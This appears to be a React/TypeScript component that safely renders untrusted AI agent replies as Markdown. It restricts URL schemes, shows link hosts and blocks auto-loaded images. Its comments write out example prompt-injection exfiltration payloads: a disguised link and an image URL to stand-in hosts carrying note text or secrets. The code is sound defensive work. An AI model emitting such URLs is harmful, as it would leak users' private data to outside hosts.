import React from 'react';
import ReactMarkdown, { defaultUrlTransform, type Components } from 'react-markdown';
import remarkGfm from 'remark-gfm';
import { hostOf, isObsidianOpenUri } from './links.ts';
import { DataTable, type Column } from '../data/DataTable.tsx';

/*
 * Agent replies are untrusted model output. react-markdown does NOT render raw HTML by
 * default (it is escaped/dropped); we deliberately do not add rehype-raw. Links are
 * restricted to http(s)/mailto by the default URL transform and always open in a new tab
 * with rel="noopener noreferrer".
 */

interface HastNode {
  type: string;
  tagName?: string;
  value?: string;
  properties?: Record<string, unknown>;
  children?: HastNode[];
}

const hastText = (n: HastNode): string =>
  n.type === 'text' ? (n.value ?? '') : (n.children ?? []).map(hastText).join('');

const elements = (n: HastNode | undefined, tag: string): HastNode[] =>
  (n?.children ?? []).filter((c) => c.type === 'element' && c.tagName === tag);

/** Convert a hast <table> into DataTable props (plain-text cells). */
function tableProps(table: HastNode): { columns: Column[]; rows: Record<string, string>[] } {
  const head = elements(elements(table, 'thead')[0], 'tr')[0];
  const ths = elements(head, 'th');
  const columns: Column[] = ths.map((th, i) => ({
    key: `c${i}`,
    label: hastText(th).trim(),
    align: th.properties?.align === 'right' ? 'right' : 'left',
  }));
  const rows = elements(elements(table, 'tbody')[0], 'tr').map((tr) =>
    Object.fromEntries(elements(tr, 'td').map((td, i) => [`c${i}`, hastText(td).trim()])),
  );
  return { columns, rows };
}

const components: Components = {
  p: ({ children }) => (
    <p className="m-0 text-body leading-[1.65] text-text-body [text-wrap:pretty]">{children}</p>
  ),
  h1: ({ children }) => (
    <h3 className="m-0 mt-[6px] text-heading leading-[1.3] font-bold text-fg-1">{children}</h3>
  ),
  h2: ({ children }) => (
    <h3 className="m-0 mt-[6px] text-heading leading-[1.3] font-bold tracking-[-0.005em] text-fg-1">
      {children}
    </h3>
  ),
  h3: ({ children }) => (
    <h4 className="m-0 mt-[4px] text-body leading-[1.3] font-bold text-fg-1">{children}</h4>
  ),
  h4: ({ children }) => (
    <h5 className="m-0 text-ui leading-[1.3] font-semibold text-fg-1">{children}</h5>
  ),
  strong: ({ children }) => <strong className="font-semibold text-fg-1">{children}</strong>,
  ul: ({ children }) => <ul className="m-0 pl-5 flex flex-col gap-2 list-disc text-text-body">{children}</ul>,
  ol: ({ children }) => (
    <ol className="m-0 pl-5 flex flex-col gap-2 list-decimal text-text-body">{children}</ol>
  ),
  li: ({ children }) => <li className="text-body leading-[1.65] [text-wrap:pretty]">{children}</li>,
  blockquote: ({ children }) => (
    <blockquote className="m-0 pl-3 border-l-2 border-border text-text-muted">{children}</blockquote>
  ),
  hr: () => <hr className="w-full border-0 border-t border-rule m-0" />,
  // Link text can hide the target (`[docs](https://evil/?d=<note text>)`), so external links
  // always show their host after the text: an injected exfil URL is visible before the click.
  a: ({ href, children }) => {
    if (isObsidianOpenUri(href)) {
      // Vault note link: opens the local Obsidian app, so no new tab and no host badge.
      return (
        <a href={href} className="text-accent-text underline underline-offset-2">
          {children}
        </a>
      );
    }
    const host = hostOf(href);
    // Screen readers get the destination too, since the visible host sits outside the anchor.
    const text = React.Children.toArray(children).every((c) => typeof c === 'string')
      ? React.Children.toArray(children).join('')
      : undefined;
    return (
      <>
        <a
          href={href}
          target="_blank"
          rel="noopener noreferrer"
          aria-label={text && host ? `${text} (opens ${host} in a new tab)` : undefined}
          className="text-accent-text underline underline-offset-2"
        >
          {children}
        </a>
        {/* Visual-only when the link's aria-label already names the host; otherwise it's the
            only place the host is spoken, so keep it in the accessibility tree. */}
        {host && (
          <span aria-hidden={text ? true : undefined} className="ml-1 text-meta text-text-muted">
            {host}
          </span>
        )}
      </>
    );
  },
  // Never auto-load images from model output: a prompt-injected `![](https://x/?d=<secret>)`
  // would exfiltrate data via the request with zero clicks. Show an explicit link instead.
  img: ({ src, alt }) =>
    typeof src === 'string' && src ? (
      <a
        href={src}
        target="_blank"
        rel="noopener noreferrer"
        className="text-accent-text underline underline-offset-2"
      >
        {alt?.trim() || 'Image'} (external image{hostOf(src) ? `, ${hostOf(src)}` : ''})
      </a>
    ) : null,
  // Fenced blocks arrive as <pre><code>; inline code has no <pre> parent.
  pre: ({ children }) => (
    <pre className="m-0 px-3 py-[10px] bg-surface-code border border-rule rounded-md font-mono text-code leading-[1.6] text-fg-3 whitespace-pre overflow-auto">
      {children}
    </pre>
  ),
  code: ({ className, children }) =>
    className?.startsWith('language-') ? (
      <code className={className}>{children}</code>
    ) : (
      <code className="px-[5px] py-[1px] rounded-xs bg-surface-active font-mono text-mono-ui text-fg-2">
        {children}
      </code>
    ),
  table: ({ node }) => {
    const { columns, rows } = tableProps(node as unknown as HastNode);
    return <DataTable columns={columns} rows={rows} />;
  },
};

// react-markdown's default also lets irc:, ircs: and xmpp: through, which would hand model
// output to external protocol handlers. Allow only http(s) and mailto (plus relative URLs),
// and exactly one extra shape: obsidian://open with vault+file params.
const ALLOWED_SCHEMES = new Set(['http', 'https', 'mailto']);
const urlTransform = (url: string): string => {
  // Same scheme detection as the default transform: a colon before any of / ? #.
  const colon = url.indexOf(':');
  const firstDelim = url.search(/[/?#]/);
  if (colon === -1 || (firstDelim !== -1 && firstDelim < colon)) return defaultUrlTransform(url);
  const scheme = url.slice(0, colon).toLowerCase();
  if (scheme === 'obsidian') return isObsidianOpenUri(url) ? url : '';
  return ALLOWED_SCHEMES.has(scheme) ? defaultUrlTransform(url) : '';
};

export const Markdown = React.memo(function Markdown({ children }: { children: string }) {
  return (
    <div className="flex flex-col gap-[14px]">
      <ReactMarkdown
        remarkPlugins={[remarkGfm]}
        components={components}
        urlTransform={urlTransform}
      >
        {children}
      </ReactMarkdown>
    </div>
  );
});
